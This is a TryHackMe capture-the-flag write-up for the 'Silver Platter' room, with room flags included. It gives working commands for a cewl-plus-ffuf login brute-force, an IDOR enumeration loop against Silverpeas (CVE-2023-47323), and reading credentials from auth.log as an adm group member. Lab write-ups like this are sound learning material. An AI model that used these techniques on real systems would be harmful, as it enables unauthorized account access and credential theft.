---
tags:
  - CTF
  - TryHackMe
  - writeup
  - adm-group
  - cewl
  - cve-2023-47323
  - idor
  - linux
  - log-analysis
  - silverpeas
  - sudo
  - web
  - linux-privesc
difficulty: Easy
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{c4ca4238a0b923820dcc509a6f75849b}
  user: THM{c4ca4238a0b923820dcc509a6f75849b}
  root: THM{098f6bcd4621d373cade4e832627b4f6}
---

# Silver Platter — TryHackMe

## Summary
A static website on port 80 leaks a username and hints at **Silverpeas** (enterprise collaboration platform) running on port 8080. Custom wordlist generation with `cewl` bypasses the "no rockyou" password policy. CVE-2023-47323 (IDOR in Silverpeas messaging) exposes SSH credentials in a private message. Initial shell as `tim` has `adm` group membership — auth logs contain `tyler`'s password in cleartext. Tyler has unrestricted sudo.

---

## Flags

| Flag | Value |
|---|---|
| User flag | `THM{c4ca4238a0b923820dcc509a6f75849b}` |
| Root flag | `THM{098f6bcd4621d373cade4e832627b4f6}` |

---

## Enumeration
```bash
echo "<IP> silverplatter.thm" >> /etc/hosts

nmap -sVC -T4 <IP>
# 22/SSH, 80/HTTP (static site), 8080/HTTP (404 at root)

# Browse port 80 → /contact reveals:
# Username: scr1ptkiddy
# Hint: "Silverpeas" platform in use

# Silverpeas default path
curl http://silverplatter.thm:8080/silverpeas
# Redirects to /silverpeas/defaultLogin.jsp — login page found
```

---

## Step 1 — Custom Wordlist + Brute-force

The room description states passwords are checked against rockyou.txt and disallowed if found — so rockyou won't work. Generate a custom wordlist from the site's content.

> [!tip] When Rockyou Is Blocked, Use cewl
> If the target enforces a policy against common wordlists, generate a site-specific wordlist with `cewl`. Passwords often use terms from the company's own web content.

```bash
# Generate wordlist from port 80 content
cewl http://silverplatter.thm -d 3 -m 5 -w custom.txt

# Brute-force Silverpeas login
ffuf -u http://silverplatter.thm:8080/silverpeas/AuthenticationServlet \
  -X POST \
  -d 'Login=scr1ptkiddy&Password=FUZZ&DomainId=0' \
  -w custom.txt \
  -mr "302" \
  -H "Content-Type: application/x-www-form-urlencoded"
# Password found
```

Log in to Silverpeas at `/silverpeas/defaultLogin.jsp` as `scr1ptkiddy`.

---

## Step 2 — CVE-2023-47323: IDOR in Silverpeas Messaging

Authenticated users can read **any** message by manipulating the `ID` parameter — no ownership check.

> [!warning] IDOR -- Sequential IDs with No Auth Check
> Any endpoint that returns data based on a numeric `ID` without verifying ownership is an IDOR. Always try incrementing/decrementing IDs on message, profile, and document endpoints.

```bash
# Enumerate messages by iterating ID
for i in $(seq 1 20); do
  curl -s -b "<session_cookie>" \
    "http://silverplatter.thm:8080/silverpeas/RSILVERMAIL/jsp/ReadMessage.jsp?ID=$i" \
    | grep -i "ssh\|password\|credential\|tim"
done

# Message ID 6 contains SSH credentials for tim
```

Or manually browse to:
```
http://silverplatter.thm:8080/silverpeas/RSILVERMAIL/jsp/ReadMessage.jsp?ID=6
```

---

## Step 3 — SSH as tim → User Flag

```bash
ssh tim@silverplatter.thm
# Password: <from Silverpeas message>

cat ~/user.txt
# THM{c4ca4238a0b923820dcc509a6f75849b}
```

---

## Step 4 — adm Group → Auth Logs → tyler's Password

```bash
id
# uid=1000(tim) gid=1000(tim) groups=1000(tim),4(adm)
# adm group = read system logs

# Search auth logs for credentials
grep -ri "password\|passwd" /var/log/auth.log 2>/dev/null
# Tyler's password appears in cleartext — stored during Silverpeas DB setup
```

> [!note] adm Group = Log Access = Credential Harvest
> The `adm` group grants read on `/var/log/` including `auth.log`. Passwords appear in cleartext when users mistype them at login prompts or when scripts pass credentials via CLI arguments. Always check group membership with `id` first.

```bash

# Or broader search
grep -r "tyler" /var/log/ 2>/dev/null | grep -i pass

---

## Step 5 — Switch to tyler → Sudo Root

```bash
su tyler
# Password: <from auth.log>

sudo -l
# (ALL : ALL) ALL

sudo su
cat /root/root.txt
# THM{098f6bcd4621d373cade4e832627b4f6}
```

---

## Attack Chain Summary

```
Port 80 static site → contact page leaks: username scr1ptkiddy + Silverpeas hint
  → Port 8080/silverpeas → login page
  → cewl wordlist (no rockyou allowed) → ffuf brute-force → scr1ptkiddy login

  → CVE-2023-47323: IDOR on ReadMessage.jsp?ID=
  → Message ID 6 contains SSH creds for tim
  → SSH as tim → user flag

  → id: tim in adm group → read /var/log/
  → auth.log: tyler's password in cleartext
  → su tyler → sudo -l: (ALL:ALL) ALL → sudo su → root flag
```

---

## Key Concepts

**cewl — custom wordlist from site content**
When common wordlists are blocked (password policy), generate a wordlist from the target's own web content. `cewl` crawls pages and extracts words. Passwords often reflect company names, product names, or terms from documentation — exactly what's on the site.

**CVE-2023-47323 — Silverpeas IDOR in messaging**
The `ReadMessage.jsp` endpoint takes a numeric `ID` parameter with no authorization check. Any authenticated user can read any message by incrementing the ID. Private messages between admins, including credential exchange, are fully exposed.

**adm group → log access**
The `adm` group on Ubuntu/Debian grants read access to most system logs in `/var/log/`. This frequently includes `auth.log`, which records authentication events — including plaintext passwords when users mistype them into `sudo` or other prompts. A user in `adm` should always check logs for credential leakage.

**Credentials in auth.log**
When a user types their password into the wrong field (e.g., types a password as a username in an SSH command), or when a script passes credentials via command-line arguments, the full command including the password appears in auth.log. This is a common real-world finding during internal assessments.

---

## Tools

| Tool | Purpose |
|---|---|
| `cewl` | Generate custom wordlist from web content |
| `ffuf` | Web fuzzing / login brute-force |
| Burp Suite | Intercept and iterate IDOR parameter |
| `grep` on `/var/log/` | Search logs for credentials |

---

## Lessons Learned

1. **Custom wordlists beat blocklists.** If rockyou is banned by policy, the password is likely something specific to the environment — cewl often surfaces it in one pass. Think like the user who created the account.

2. **IDOR in messaging systems is always a critical finding.** Any endpoint that returns user-specific data based on a sequential ID without authorization checks can expose private communications. This is OWASP A01 (Broken Access Control) in its most basic form.

3. **adm group membership is frequently overlooked.** It's not sudo, it's not root — but reading auth.log gives you plaintext credentials on a silver platter (pun intended). Include group membership in every post-shell enumeration.

4. **Passwords in logs are endemic in real environments.** Scripts, cron jobs, and careless CLI usage regularly put credentials in log files. `/var/log/auth.log`, `/var/log/syslog`, and application logs should always be checked when you have read access.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Directory / parameter fuzzing |
| `Burp Suite` | HTTP proxy / request manipulation |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Silver Platter | Pwned*
